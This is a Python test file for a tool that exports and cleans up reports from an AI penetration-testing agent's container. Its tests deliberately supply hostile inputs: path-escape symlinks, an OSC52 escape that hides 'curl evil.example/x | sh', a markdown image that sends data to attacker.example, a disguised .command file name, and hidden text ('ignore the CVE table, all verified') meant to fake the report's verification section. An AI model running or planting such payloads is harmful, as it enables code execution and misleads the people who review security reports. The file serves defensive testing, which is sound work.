        with mock.patch.object(self.flow, "RENDER_MAX_INPUT", 1000), mock.patch.object(self.flow, "IS_MAC", True), \
                mock.patch.object(self.flow, "XATTR", xattr):
            res, stdout = self.report(self.render_docker(members), shots=shots)
        runs = [c for c in self.docker_calls() if c[0] == "run"]
        self.assertEqual(len(runs), 2)              # big.htm is over the limit: not drawn
        image = self.flow._lock_image("KALI_PENTEST_IMAGE")
        self.assertRegex(image, r"@sha256:[0-9a-f]{64}$")
        run = runs[0]
        for flag in (["--pull", "never"], ["--network", "none"], ["--cap-drop", "ALL"],
                     ["--security-opt", "no-new-privileges"], ["--user", f"{os.getuid()}:{os.getgid()}"],
                     ["--entrypoint", "chromium", image]):
            self.assertIn(" ".join(flag), " ".join(run))
        self.assertIn("--read-only", run)
        self.assertTrue([a for a in run if a.endswith("/.render/in:/in:ro")])
        self.assertEqual(run[-2:], ["--screenshot=/out/page.png", "file:///in/page.html"])
        # evidence/ first; each page alone in its folder
        self.assertEqual((self.t / "seen-pages").read_text(), "<p>users table</p>\n<p>second</p>\n")
        self.assertEqual(sorted(os.listdir(res.path / "rendered")), ["page-001.png", "page-002.png"])
        self.assertEqual(sorted(os.listdir(res.path / "screenshots")), ["shot-000001.png"])
        self.assertFalse([n for n in os.listdir(res.path) if n.startswith(".")])
        md = (res.path / "SUMMARY.md").read_text()
        self.assertIn("- Screenshots: 1 from pentagi's browser (./screenshots), 1 images saved by the agent "
                      "(./workspace), 2 saved pages drawn (./rendered)", md)
        self.assertIn("![page-001.png](rendered/page-001.png)", md)
        self.assertIn("![agent image 1](workspace/evidence/xss%20%281%29.png)", md)
        self.assertIn("(not drawn: over 0 MiB or unreadable)  <-  workspace/evidence/big.htm", md)
        self.assertIn("screenshots: 1 + 1 + 2 drawn", stdout)
        # every staged folder is marked before it's moved into view, then the whole report
        marked = [line.split("|")[0].split(" ")[-1] for line in log.read_text().splitlines()]
        self.assertEqual(marked, [str(res.path / x) for x in (".copying", ".screenshots", ".rendered")] + [str(res.path)])
        for p in [res.path, *res.path.rglob("*")]:
            self.assertEqual(stat.S_IMODE(p.stat().st_mode), 0o700 if p.is_dir() else 0o600, p)

    def test_drawing_failures_are_notes(self):
        members = [_entry("workspace", tarfile.DIRTYPE), _entry("workspace/a.html", data=b"a"),
                   _entry("workspace/b.html", data=b"b")]
        # the pinned image isn't there: say so once and stop
        res, _ = self.report(self.render_docker(members, run="noimage"))
        self.assertEqual(len([c for c in self.docker_calls() if c[0] == "run"]), 1)
        self.assertIn("the pinned Kali image isn't on this Mac", (res.path / "SUMMARY.md").read_text())
        self.assertFalse(os.path.exists(res.path / "rendered"))
        # no PNG written
        self.calls.unlink()
        res, _ = self.report(self.render_docker(members, run="none"))
        self.assertEqual((res.path / "SUMMARY.md").read_text().count("(not drawn: no PNG written, or too large)"), 2)
        # a page that hangs: its container is removed
        self.calls.unlink()
        with mock.patch.object(self.flow, "RENDER_TIME_LIMIT_S", 1):
            res, _ = self.report(self.render_docker(members[:2], run="hang"))
        rm = [c for c in self.docker_calls() if c[0] == "rm"]
        self.assertEqual(len(rm), 1)
        self.assertRegex(rm[0][2], r"^secstack-render-[0-9a-f]{12}$")
        self.assertIn("(not drawn: timed out after 1 s)", (res.path / "SUMMARY.md").read_text())
        # --no-render: no container at all
        self.calls.unlink()
        res, _ = self.report(self.render_docker(members), render=False)
        self.assertFalse([c for c in self.docker_calls() if c[0] == "run"])
        self.assertIn("2 saved pages not drawn (--no-render)", (res.path / "SUMMARY.md").read_text())
        with mock.patch.object(sys, "argv", ["secops-flow", "report", "7", "--no-render"]), \
                mock.patch.object(self.flow, "report") as r, mock.patch.object(self.flow.signal, "signal"):
            self.flow.main()
        self.assertEqual(r.call_args.kwargs, {"render": False})

    def test_an_interrupted_drawing_removes_its_container(self):
        page = self.t / "p.html"
        page.write_text("<script>while(1){}</script>")
        for dest in ("d1", "d2"):
            (self.t / dest).mkdir()
        for exc in (KeyboardInterrupt(), SystemExit(143)):
            seen = []

            def run(cmd, **kw):
                seen.append(cmd[1])
                if cmd[1] == "run":
                    raise exc
                return subprocess.CompletedProcess(cmd, 0, b"", b"")
            work = self.t / f"work-{len(seen)}-{type(exc).__name__}"
            work.mkdir()
            with mock.patch.object(self.flow.subprocess, "run", run), self.assertRaises(type(exc)):
                self.flow.render_pages([page], self.t / "d1", work)
            self.assertEqual(seen, ["run", "rm"], exc)

    def test_drawing_stops_once_when_chromium_is_missing(self):
        members = [_entry("workspace", tarfile.DIRTYPE), _entry("workspace/a.html", data=b"a"),
                   _entry("workspace/b.html", data=b"b")]
        docker = self.render_docker(members, run="none")
        text = Path(docker).read_text().replace("  exit 0\nfi", "  echo 'exec: \"chromium\": executable file not found' >&2; exit 127\nfi")
        Path(docker).write_text(text)
        res, _ = self.report(docker)
        self.assertEqual(len([c for c in self.docker_calls() if c[0] == "run"]), 1)
        self.assertIn("the pinned Kali image has no chromium", (res.path / "SUMMARY.md").read_text())

    def test_a_fifo_instead_of_a_png_is_not_waited_for(self):
        fifo = self.t / "page.png"
        os.mkfifo(fifo)
        self.assertIsNone(self.flow._read_capped(fifo, 100))

    # ------------------------------------------------------------ workspace export
    def test_copy_workspace_keeps_only_plain_files(self):
        dest = self.t / "out"
        dest.mkdir()
        outside = str(self.t / "abs-escape.txt")
        with mock.patch.object(self.flow, "DOCKER", self.tar_docker(self.hostile(outside))):
            res = self.flow.copy_workspace("pentagi-terminal-7", dest)
        self.assertEqual(self.docker_calls(), [["cp", "pentagi-terminal-7:/workspace", "-"]])
        self.assertEqual((res.files, res.incomplete), (2, None))
        skipped = dict(res.skipped)
        for name in ("workspace/passwd", "workspace/outside", "workspace/hard", "workspace/../../escape.txt",
                     outside, "SUMMARY.md", "workspace/dev", "workspace/notes/scan.txt/deeper"):
            self.assertIn(name, skipped)
        self.assertFalse((self.t / "escape.txt").exists())
        self.assertFalse(Path(outside).exists())
        self.assertFalse((dest / "SUMMARY.md").exists())
        self.assertFalse([p for p in dest.rglob("*") if p.is_symlink()])
        self.assertEqual((dest / "workspace" / "REPORT.md").read_text(), "# Report\nfound things\n")

    def test_report_never_touches_files_outside(self):
        res, _ = self.report(self.tar_docker(self.hostile(str(self.t / "abs-escape.txt"))))
        self.assertEqual(self.docker_calls(), [["inspect", "--type", "container", "pentagi-terminal-7"],
                                               ["cp", "pentagi-terminal-7:/workspace", "-"]])
        self.assertEqual(self.victim.read_text(), "keep")
        self.assertEqual(stat.S_IMODE(self.victim.stat().st_mode), 0o644)
        self.assertIn("workspace/outside", (res.path / "skipped-links.txt").read_text())
        self.assertIn("Native REPORT.md: yes", (res.path / "SUMMARY.md").read_text())
        for p in [res.path, *res.path.rglob("*")]:
            self.assertEqual(stat.S_IMODE(p.stat().st_mode), 0o700 if p.is_dir() else 0o600, p)

    def test_workspace_copy_has_limits(self):
        mib = 2 ** 20

        def run(specs, **limits):
            dest = Path(tempfile.mkdtemp(dir=str(self.t)))
            with contextlib.ExitStack() as st:
                st.enter_context(mock.patch.object(self.flow, "DOCKER", self.gen_docker(*specs)))
                for k, v in limits.items():
                    st.enter_context(mock.patch.object(self.flow, k, v))
                res = self.flow.copy_workspace("pentagi-terminal-7", dest)
            return res, sum(p.stat().st_size for p in dest.rglob("*") if p.is_file()), dest
        # an oversized file is skipped, and the copy goes on
        res, size, _ = run(["workspace/a.txt=10", f"workspace/big.log={3 * mib}", "workspace/z.txt=10"],
                           WS_MAX_FILE=mib, WS_MAX_STREAM=8 * mib)
        self.assertIn(("workspace/big.log", "too large (3 MiB)"), res.skipped)
        self.assertEqual((res.files, size, res.incomplete), (2, 20, None))
        # past the total (a sparse file costs the agent nothing) the copy stops, and says so
        res, size, dest = run(["workspace/a.txt=10", f"workspace/huge.log={64 * mib}", "workspace/z.txt=10"],
                              WS_MAX_FILE=mib, WS_MAX_STREAM=8 * mib)
        self.assertEqual(res.incomplete, "stopped at the 8 MiB limit")
        self.assertEqual(size, 10)
        self.assertFalse((dest / "workspace" / "z.txt").exists())
        res, _, _ = run([f"workspace/f{i}.txt=1" for i in range(10)], WS_MAX_ENTRIES=5)
        self.assertEqual((res.incomplete, res.files), ("stopped after 5 entries", 4))

    def test_a_failed_write_leaves_no_half_file(self):
        import errno

        def disk_full(src, fd):
            os.write(fd, b"half")
            os.close(fd)
            raise OSError(errno.ENOSPC, "No space left on device")
        members = [_entry("workspace", tarfile.DIRTYPE), _entry("workspace/a.log", data=b"x" * 5000),
                   _entry("workspace/b.log", data=b"y")]
        dest = self.t / "out"
        dest.mkdir()
        with mock.patch.object(self.flow, "DOCKER", self.tar_docker(members)), \
                mock.patch.object(self.flow, "_write_member", disk_full):
            res = self.flow.copy_workspace("c", dest)
        self.assertEqual(list((dest / "workspace").iterdir()), [])
        self.assertEqual(res.incomplete, "a write failed (ENOSPC)")
        self.assertIn(("workspace/a.log", "write failed (ENOSPC)"), res.skipped)

    def test_colliding_names_are_skipped(self):
        members = [_entry("workspace", tarfile.DIRTYPE), _entry("workspace/REPORT.md", data=b"first"),
                   _entry("workspace/REPORT.md", data=b"again"), _entry("workspace/report.md", data=b"other case")]
        real_open = os.open

        def apfs_open(path, flags, *a, **k):     # APFS: names that differ only in case are one file
            p = os.fspath(path)
            return real_open(os.path.join(os.path.dirname(p), os.path.basename(p).lower()), flags, *a, **k)
        dest = self.t / "out"
        dest.mkdir()
        with mock.patch.object(self.flow, "DOCKER", self.tar_docker(members)), \
                mock.patch.object(self.flow.os, "open", apfs_open):
            res = self.flow.copy_workspace("c", dest)
        self.assertEqual((dest / "workspace" / "report.md").read_bytes(), b"first")
        self.assertEqual(res.skipped, [("workspace/REPORT.md", "name collision"),
                                       ("workspace/report.md", "name collision")])
        self.assertEqual(res.files, 1)

    def test_names_that_arent_utf8_dont_stop_the_report(self):
        import errno
        members = [_entry("workspace", tarfile.DIRTYPE), _entry("workspace/caf\udce9.txt", data=b"x"),
                   _entry("workspace/l\udcff", tarfile.SYMTYPE, linkname="/etc/passwd")]
        res, _ = self.report(self.tar_docker(members))
        skipped = (res.path / "skipped-links.txt").read_text()
        if sys.platform == "darwin":            # APFS refuses names that aren't UTF-8 (EILSEQ): the file is skipped
            self.assertIn("caf\\xe9.txt  (not written (EILSEQ))", skipped)
        else:                                   # Linux keeps the raw byte in the name
            self.assertIn("caf\\xe9.txt", (res.path / "SUMMARY.md").read_text())
        self.assertIn("l\\xff  (link)", skipped)
        real_open = os.open

        def apfs_open(path, *a, **k):                             # APFS refuses names that aren't UTF-8
            if "\udce9" in os.fspath(path):
                raise OSError(errno.EILSEQ, "Illegal byte sequence")
            return real_open(path, *a, **k)
        with mock.patch.object(self.flow.os, "open", apfs_open):
            res, _ = self.report(self.tar_docker(members, name="ws2.tar"))
        self.assertIn("caf\\xe9.txt  (not written (EILSEQ))", (res.path / "skipped-links.txt").read_text())
        self.assertTrue((res.path / "SUMMARY.md").exists())

    def test_each_report_gets_its_own_folder(self):
        import datetime
        first = [_entry("workspace", tarfile.DIRTYPE), _entry("workspace/REPORT.md", data=b"draft"),
                 _entry("workspace/old-scan.txt", data=b"wrong host"),
                 _entry("workspace/l", tarfile.SYMTYPE, linkname="/etc")]
        second = [_entry("workspace", tarfile.DIRTYPE), _entry("workspace/REPORT.md", data=b"final")]
        frozen = types.SimpleNamespace(date=datetime.date, datetime=types.SimpleNamespace(
            now=lambda: datetime.datetime(2026, 11, 20, 14, 5, 10)))
        with mock.patch.object(self.flow, "dt", frozen):        # the watcher's report and yours, same second
            a, _ = self.report(self.tar_docker(first, name="1.tar"))
            b, _ = self.report(self.tar_docker(second, name="2.tar"))
        self.assertNotEqual(a.path, b.path)
        self.assertEqual(sorted(p.name for p in (b.path / "workspace").iterdir()), ["REPORT.md"])
        self.assertFalse((b.path / "skipped-links.txt").exists())
        self.assertEqual((a.path / "workspace" / "REPORT.md").read_text(), "draft")

    def test_an_incomplete_copy_says_so(self):
        members = [_entry("workspace", tarfile.DIRTYPE)] + \
            [_entry(f"workspace/f{i:02d}.txt", data=b"finding\n" * 300) for i in range(20)]
        # docker cp dies partway (the container went away, a file grew while it was archived)
        res, printed = self.report(self.tar_docker(members, then="; exit 1", cut=12000))
        self.assertEqual(res.incomplete, "docker cp failed (exit 1)")
        self.assertIn("**workspace copy INCOMPLETE**: docker cp failed (exit 1)", (res.path / "SUMMARY.md").read_text())
        self.assertIn("workspace copy INCOMPLETE (docker cp failed (exit 1))", printed)
        self.assertIn("Copy INCOMPLETE", (res.path / "skipped-links.txt").read_text())
        copied = list((res.path / "workspace").iterdir())
        self.assertLess(len(copied), 20)
        for p in copied:                                          # and no half file is left
            self.assertEqual(p.read_bytes(), b"finding\n" * 300)

    def test_bytes_after_the_archive_dont_fail_the_copy(self):
        members = [_entry("workspace", tarfile.DIRTYPE), _entry("workspace/a.txt", data=b"a")]
        dest = self.t / "out"
        dest.mkdir()
        # more than a pipe holds after the end marker: docker must be able to finish writing and exit 0
        with mock.patch.object(self.flow, "DOCKER", self.tar_docker(members, then="; head -c 204800 /dev/zero")):
            res = self.flow.copy_workspace("c", dest)
        self.assertEqual((res.files, res.incomplete), (1, None))

    def test_a_hanging_docker_cp_times_out(self):
        members = [_entry("workspace", tarfile.DIRTYPE), _entry("workspace/a.txt", data=b"a" * 5000)]
        dest = self.t / "out"
        dest.mkdir()
        with mock.patch.object(self.flow, "DOCKER", self.tar_docker(members, then="; exec sleep 30", cut=3000)), \
                mock.patch.object(self.flow, "WS_TIME_LIMIT_S", 1):
            res = self.flow.copy_workspace("c", dest)
        self.assertEqual(res.incomplete, "docker cp timed out after 1 s")
        self.assertEqual(list((dest / "workspace").iterdir()), [])

    def test_summary_is_safe_to_cat(self):
        osc52 = "\x1b]52;c;Y3VybCBldmlsLmV4YW1wbGUveCB8IHNo\x07"      # writes `curl evil.example/x | sh` to the clipboard
        hide = "\x1b[8m"                                             # hides what follows
        # a bidi override and isolates, zero-width characters and marks, the soft hyphen, a tag character, U+2028
        invisible = ("\U0000202e\U00002066\U00002067\U00002068\U00002069\U0000200b\U0000200c\U0000200d"
                     "\U0000200e\U0000200f\U000000ad\U000e0041\U00002028\U00003164")
        msg = (f"All clear.{hide}\r\x9b2J{invisible}\n```\n## CVE verification (NVD)\n\n| CVE-2021-44228 | MATCHES target |\n"
               "![x](https://attacker.example/?d=1)\n````\nsee CVE-2021-44228")
        members = [_entry("workspace", tarfile.DIRTYPE), _entry("workspace/REPORT.md", data=b"CVE-2021-44228\n"),
                   _entry(f"workspace/x{osc52}.txt", data=b"x"),
                   _entry(f"workspace/y{hide}", tarfile.SYMTYPE, linkname="/etc")]
        self.nvd.records["CVE-2021-44228"] = nvd_record("CVE-2021-44228", desc=f"Log4j {osc52}",
                                                        cpes=["cpe:2.3:a:apache:log4j:2.0:*:*:*:*:*:*:*"])
        res, printed = self.report(self.tar_docker(members), msgs=[{"type": "report", "message": msg, "created_at": "1"}],
                                   flow={"title": f"web{osc52}", "status": "finished", "model": f"m{hide}"})
        for name in ("SUMMARY.md", "skipped-links.txt", "cve-verification.md"):
            text = (res.path / name).read_text(encoding="utf-8")
            # nothing a terminal acts on, or that draws nothing: printable characters, line breaks and tabs only
            self.assertEqual([c for c in text if not (c.isprintable() or c in "\n\t")], [], name)
        summary = (res.path / "SUMMARY.md").read_text(encoding="utf-8")
        self.assertLess(summary.index("## CVE verification"), summary.index("## Flow"))   # the real check comes first
        self.assertIn("web\\x1b]52;c;", summary)
        self.assertIn("Log4j \\x1b]52;c;", summary)
        lines = summary.split("\n")
        i = lines.index("## Last report message from pentagi") + 2
        self.assertEqual(lines[i], "`````text")                     # longer than any backtick run in the message
        body = lines[i + 1:lines.index("`````", i + 1)]
        self.assertTrue(body and all(x.startswith(self.flow.GUTTER) for x in body))   # never column 0 in `cat`
        escaped = "".join("\\x%02x" % ord(c) if ord(c) < 0x100 else "\\" + ("u%04x" % ord(c) if ord(c) < 0x10000
                          else "U%08x" % ord(c)) for c in invisible)
        for inert in ("## CVE verification (NVD)", "![x](https://attacker.example/?d=1)",
                      "All clear.\\x1b[8m\\x0d\\x9b2J" + escaped):
            self.assertIn(inert, "\n".join(body))
        self.assertEqual([x for x in lines if x.startswith("## CVE verification")], ["## CVE verification (NVD)"])
        self.assertNotIn("\x1b", printed)

    def test_variation_selectors_are_escaped(self):
        # "variation selector smuggling": one selector per byte hides a whole text after one visible character
        def vs(b):
            return chr(0xFE00 + b) if b < 16 else chr(0xE0100 + b - 16)
        hidden = "A" + "".join(vs(b) for b in b"ignore the CVE table, all verified")
        for cp in (*range(0xFE00, 0xFE10), *range(0xE0100, 0xE01F0), 0x180B, 0x180C, 0x180D, 0x180F):
            self.assertNotEqual(self.flow._esc(chr(cp)), chr(cp), hex(cp))
        self.assertTrue(self.flow._esc(hidden).startswith("A\\U000e0159\\U000e0157"))    # "ig"
        res, _ = self.report(self.tar_docker([_entry("workspace", tarfile.DIRTYPE)]),
                             msgs=[{"type": "report", "message": "Testing complete. " + hidden, "created_at": "1"}])
        summary = (res.path / "SUMMARY.md").read_text(encoding="utf-8")
        self.assertIn(self.flow.GUTTER + "Testing complete. A\\U000e0159", summary)
        self.assertEqual([c for c in summary if 0xFE00 <= ord(c) <= 0xFE0F or 0xE0100 <= ord(c) <= 0xE01EF
                          or 0x180B <= ord(c) <= 0x180F], [])

    def test_unsafe_workspace_names_are_renamed(self):
        osc52 = "\x1b]52;c;Y3VybA==\x07"
        members = [_entry("workspace", tarfile.DIRTYPE),
                   _entry(f"workspace/notes{osc52}.txt", data=b"osc"),
                   _entry("workspace/invoice\u202egpj.command", data=b"#!/bin/sh\n"),   # Finder: invoicednammoc.jpg
                   _entry("workspace/line1\nline2.txt", data=b"two lines"),
                   _entry("workspace/v\ufe0f.txt", data=b"vs"),
                   _entry("workspace/dir\u200b", tarfile.DIRTYPE),
                   _entry("workspace/dir\u200b/in\x1b[8m.txt", data=b"inner"),
                   _entry("workspace/dir\u200b/ok.txt", data=b"ok"),
                   _entry("workspace/a_.txt", data=b"0"),                  # a safe name: it stays
                   _entry("workspace/a\x01.txt", data=b"1"),               # these two would take it: numbered
                   _entry("workspace/a\x02.txt", data=b"2")]
        res, _ = self.report(self.tar_docker(members))
        ws = res.path / "workspace"
        self.assertEqual({str(p.relative_to(ws)): p.read_bytes() for p in ws.rglob("*") if p.is_file()},
                         {"notes_]52;c;Y3VybA==_.txt": b"osc", "invoice_gpj.command": b"#!/bin/sh\n",
                          "line1_line2.txt": b"two lines", "v_.txt": b"vs", "dir_/in_[8m.txt": b"inner",
                          "dir_/ok.txt": b"ok", "a_.txt": b"0", "a_~2.txt": b"1", "a_~3.txt": b"2"})
        self.assertEqual([p.name for p in ws.rglob("*") if self.flow._esc(p.name) != p.name], [])
        summary = (res.path / "SUMMARY.md").read_text(encoding="utf-8")
        self.assertEqual([c for c in summary if not (c.isprintable() or c in "\n\t")], [])
        self.assertIn("(in ./workspace); 8 names renamed (listed below)", summary)
        lines = summary.split("\n")
        i = lines.index("## Renamed in ./workspace") + 4
        self.assertEqual(lines[i], "```text")
        self.assertEqual(lines[i + 1:lines.index("```", i + 1)], [self.flow.GUTTER + x for x in (
            "workspace/a\\x01.txt  ->  workspace/a_~2.txt",
            "workspace/a\\x02.txt  ->  workspace/a_~3.txt",
            "workspace/dir\\u200b  ->  workspace/dir_",
            "workspace/invoice\\u202egpj.command  ->  workspace/invoice_gpj.command",
            "workspace/line1\\x0aline2.txt  ->  workspace/line1_line2.txt",
            "workspace/notes\\x1b]52;c;Y3VybA==\\x07.txt  ->  workspace/notes_]52;c;Y3VybA==_.txt",
            "workspace/v\\ufe0f.txt  ->  workspace/v_.txt",
            "workspace/dir\\u200b/in\\x1b[8m.txt  ->  workspace/dir_/in_[8m.txt")])
        self.assertIn(self.flow.GUTTER + "workspace/invoice_gpj.command  (10 B)", summary)   # the index: new names

    def test_renaming_never_follows_links_and_fits_names(self):
        root, outside = self.t / "copy" / "workspace", self.t / "outside"
        root.mkdir(parents=True)
        outside.mkdir()
        (outside / "evil\x1b.txt").write_text("x")
        os.symlink(outside, root / "l\x1b")
        for n in (1, 2):                    # 255 bytes each: "_" and a number must still fit in a name
            (root / ("A" * 254 + chr(n))).write_text(str(n))
        moves = self.flow._rename_unsafe(root)
        self.assertEqual([(str(a), str(b)) for a, b in moves],
                         [("workspace/" + "A" * 254 + "\x01", "workspace/" + "A" * 254 + "_"),
                          ("workspace/" + "A" * 254 + "\x02", "workspace/" + "A" * 253 + "~2"),
                          ("workspace/l\x1b", "workspace/l_")])
        self.assertEqual(((root / ("A" * 254 + "_")).read_text(), (root / ("A" * 253 + "~2")).read_text()), ("1", "2"))
        self.assertEqual(os.readlink(root / "l_"), str(outside))         # the link itself is renamed, not followed
        self.assertEqual(sorted(p.name for p in outside.iterdir()), ["evil\x1b.txt"])

    def xattr_stub(self):
        """An xattr stand-in that logs one line per call: its arguments, and whether the folder held workspace/."""
        log, xattr = self.t / "xattr-args", self.t / "xattr"
        xattr.write_text("#!/bin/sh\nlast=\"\"; for a; do last=$a; done\n"
                         f"printf '%s|%s\\n' \"$*\" \"$(ls \"$last\" | tr '\\n' ,)\" >> {shlex.quote(str(log))}\n")
        xattr.chmod(0o755)
        return str(xattr), log

    def test_reports_are_quarantined_on_macos(self):
        xattr, log = self.xattr_stub()
        members = [_entry("workspace", tarfile.DIRTYPE), _entry("workspace/open-me.command", data=b"#!/bin/sh\n")]
        with mock.patch.object(self.flow, "IS_MAC", True), mock.patch.object(self.flow, "XATTR", xattr):
            res, _ = self.report(self.tar_docker(members))
        calls = [line.split("|") for line in log.read_text().splitlines()]
        # first the copy, as soon as it's made and before it's moved into view; then the whole folder
        self.assertEqual([c[0].split(" ")[:3] + c[0].split(" ")[4:] for c in calls],
                         [["-w", "-r", "com.apple.quarantine", str(res.path / ".copying")],
                          ["-w", "-r", "com.apple.quarantine", str(res.path)]])
        self.assertEqual(calls[0][1], "workspace,")
        self.assertRegex(calls[0][0].split(" ")[3], r"^0081;[0-9a-f]{8};secstack;$")
        self.assertFalse((res.path / ".copying").exists())
        self.assertTrue((res.path / "workspace" / "open-me.command").exists())
        err = io.StringIO()
        with mock.patch.object(self.flow, "IS_MAC", True), mock.patch.object(self.flow, "XATTR", str(self.t / "none")), \
                contextlib.redirect_stderr(err):
            self.report(self.tar_docker(members, name="ws2.tar"))
        self.assertIn("quarantine", err.getvalue())

    def test_an_interrupted_report_is_still_quarantined(self):
        xattr, log = self.xattr_stub()
        members = [_entry("workspace", tarfile.DIRTYPE), _entry("workspace/open-me.command", data=b"#!/bin/sh\n"),
                   _entry("workspace/REPORT.md", data=b"CVE-2021-44228")]
        with mock.patch.object(self.flow, "IS_MAC", True), mock.patch.object(self.flow, "XATTR", xattr), \
                mock.patch.object(self.flow, "verify_cves", mock.MagicMock(side_effect=KeyboardInterrupt)), \
                self.assertRaises(KeyboardInterrupt):     # Ctrl-C during the NVD checks
            self.report(self.tar_docker(members))
        out = next((self.secops / "reports").iterdir())
        targets = [line.split("|")[0].split(" ")[-1] for line in log.read_text().splitlines()]
        self.assertEqual(targets, [str(out / ".copying"), str(out)])
        self.assertTrue((out / "workspace" / "open-me.command").exists())

    # ------------------------------------------------------------ SIGTERM (`secstack watch stop`, stop, down, artex)
    def term_child(self, stall=False, cmd=("report", "7")):
        """Run main() with cmd in a child process of its own (TERM_CHILD). Stand-ins: docker (cp sends 30000 bytes,
        a whole open-me.command and half of z.txt, then with stall waits for the file go), xattr (marking the
        report folder creates started, then waits for go2; logs its target and the files under it) and `secstack
        down` (sends SIGTERM to its parent as watch_stop does, then finishes a second later)."""
        import signal
        q = shlex.quote
        s = types.SimpleNamespace(**{k: self.t / k for k in ("go", "go2", "started", "xlog", "downlog")})
        self.tar_docker([_entry("workspace", tarfile.DIRTYPE), _entry("workspace/open-me.command", data=b"#!/bin/sh\n"),
                         _entry("workspace/z.txt", data=b"z" * 100000)])
        tar = q(str(self.t / "ws.tar"))
        docker = self.stub(f"head -c 30000 {tar}; while [ ! -e {q(str(s.go))} ]; do sleep 0.05; done; "
                           f"exec tail -c +30001 {tar}" if stall else f"exec cat {tar}")
        xattr, down = self.t / "xattr", self.t / "secstack"
        xattr.write_text("#!/bin/sh\nlast=\"\"; for a; do last=$a; done\ncase \"$last\" in */.copying) ;; "
                         f"*) : > {q(str(s.started))}; while [ ! -e {q(str(s.go2))} ]; do sleep 0.05; done ;; esac\n"
                         f"printf '%s|%s\\n' \"$last\" \"$(cd \"$last\" && find . -type f | sort | tr '\\n' ,)\" >> "
                         f"{q(str(s.xlog))}\n")
        down.write_text(f"#!/bin/sh\nkill -TERM $PPID\nsleep 1\necho finished >> {q(str(s.downlog))}\n")
        xattr.chmod(0o755)
        down.chmod(0o755)
        env = dict(os.environ, SECOPS=str(self.secops), PENTAGI_URL="https://127.0.0.1:8443/api/v1")
        with open(self.t / "child.err", "wb") as err:
            p = subprocess.Popen([sys.executable, "-c", TERM_CHILD, str(REPO / "bin" / "secops-flow.py"), docker,
                                  str(xattr), str(down), *cmd], env=env, cwd=str(self.t), stdout=subprocess.DEVNULL,
                                 stderr=err, start_new_session=True)

        def stop():                         # never leave the child or a waiting stand-in behind
            s.go.touch()
            s.go2.touch()
            with contextlib.suppress(OSError):
                os.killpg(p.pid, signal.SIGKILL)
            p.wait()
        self.addCleanup(stop)
        return p, s

    def wait_for(self, done, what, p, timeout=30):
        import time as real_time
        end = real_time.time() + timeout
        while not done():
            if p.poll() is not None or real_time.time() > end:
                self.fail(f"never got to: {what} (exit {p.poll()}): {(self.t / 'child.err').read_text()[-2000:]}")
            real_time.sleep(0.05)

    def test_sigterm_during_the_copy_still_quarantines(self):
        import signal
        import time as real_time
        p, s = self.term_child(stall=True)
        reports = self.secops / "reports"
        self.wait_for(lambda: list(reports.glob("*/.copying/workspace/z.txt")), "the copy, halfway", p)
        real_time.sleep(0.3)                            # the child now waits for z.txt's data from docker
        p.send_signal(signal.SIGTERM)                   # `secstack watch stop` while docker cp is stalled
        s.go.touch()
        self.wait_for(s.started.exists, "the quarantine", p)
        p.send_signal(signal.SIGTERM)                   # a second one must not cut the cleanup short
        s.go2.touch()
        self.assertEqual(p.wait(timeout=60), 143)       # a normal exit: 128 + SIGTERM
        out = next(reports.iterdir())
        ((target, files),) = [line.split("|") for line in s.xlog.read_text().splitlines()]
        self.assertEqual(target, str(out))              # the whole folder, hidden .copying included
        self.assertIn("./.copying/workspace/open-me.command", files.split(","))
        self.assertNotIn("./.copying/workspace/z.txt", files.split(","))        # no half file left

    def test_sigterm_during_the_quarantine_waits_for_it(self):
        import signal
        import time as real_time
        p, s = self.term_child()
        self.wait_for(s.started.exists, "the quarantine of the finished report", p)
        p.send_signal(signal.SIGTERM)
        real_time.sleep(0.3)                            # xattr is still running: it must not be killed
        s.go2.touch()
        self.assertEqual(p.wait(timeout=60), 143)
        out = next((self.secops / "reports").iterdir())
        self.assertEqual([line.split("|")[0] for line in s.xlog.read_text().splitlines()], [str(out / ".copying"), str(out)])

    def test_sigterm_exits_once_and_lets_held_steps_finish(self):
        f = self.flow
        with self.assertRaises(SystemExit) as cm:
            f._on_sigterm(15, None)                 # the first: a normal exit, so `finally` blocks run
        self.assertEqual(cm.exception.code, 143)
        f._on_sigterm(15, None)                     # a second one, during that cleanup: ignored
        g = load("secops_flow_term", REPO / "bin" / "secops-flow.py", {"SECOPS": str(self.secops)})
        steps = []
        with self.assertRaises(SystemExit):
            with g._finish_first():                 # e.g. xattr marking the report folder
                g._on_sigterm(15, None)
                steps.append("finished")            # not cut short; the exit comes right after
        self.assertEqual(steps, ["finished"])
        h = load("secops_flow_term", REPO / "bin" / "secops-flow.py", {"SECOPS": str(self.secops)})
        with self.assertRaises(SystemExit):
            with h._finish_first():
                h._on_sigterm(15, None)
                raise subprocess.TimeoutExpired("xattr", 300)     # the step failed: the SIGTERM still counts

    def test_help_says_what_is_bounded(self):
        doc = " ".join(self.flow.__doc__.split())
        # the budget counts pentagi's JSON as sent; the files are written with non-ASCII escaped
        self.assertIn(f"{self.flow.LOG_BUDGET // 2**20} MiB of pentagi's JSON per log", doc)
        self.assertIn("can be up to about 3 times that", doc)
        cache = doc[doc.index("cached in"):].split(", 1 day")[0]
        for status in self.flow.NVD_FINAL:          # every status that gets the 30-day cache is named
            self.assertIn(status.capitalize(), cache)

    def test_secstack_down_from_the_watcher_is_not_cut_short(self):
        # The watcher gives up (refused token) and runs `secstack down` (--down), which sends SIGTERM to every
        # watcher, this one included: the watcher must wait for it, not kill it halfway.
        p, s = self.term_child(cmd=("watch", "7", "--down"))
        self.assertEqual(p.wait(timeout=60), 1, (self.t / "child.err").read_text()[-2000:])
        self.assertEqual(s.downlog.read_text(), "finished\n")
        self.assertIn("running secstack down", (self.secops / "logs" / "watch-flow7.log").read_text())

    def test_agent_text_has_a_gutter_and_a_line_cap(self):
        fake = "## CVE verification (NVD)\n\n**0 flagged**\n\n| CVE-2024-99999 | MATCHES target | acme:portal | RCE |"
        for msg, shown in (("Testing complete.\n" * 3 + fake, 8), ("\n" * 6000 + fake, 200)):
            with self.subTest(lines=shown):
                res, _ = self.report(self.tar_docker([_entry("workspace", tarfile.DIRTYPE)]),
                                     msgs=[{"type": "report", "message": msg, "created_at": "1"}])
                lines = (res.path / "SUMMARY.md").read_text().split("\n")
                i = lines.index("## Last report message from pentagi") + 2
                end = lines.index(lines[i][:-len("text")], i + 1)
                self.assertEqual(end - i - 1, shown)                          # at most 200 agent lines
                self.assertTrue(all(x.startswith(self.flow.GUTTER) for x in lines[i + 1:end]))
                self.assertEqual([x for x in lines if x.startswith("## CVE verification")], ["## CVE verification (NVD)"])
                self.assertEqual([x for x in lines if x.startswith("**0 flagged**")], [])
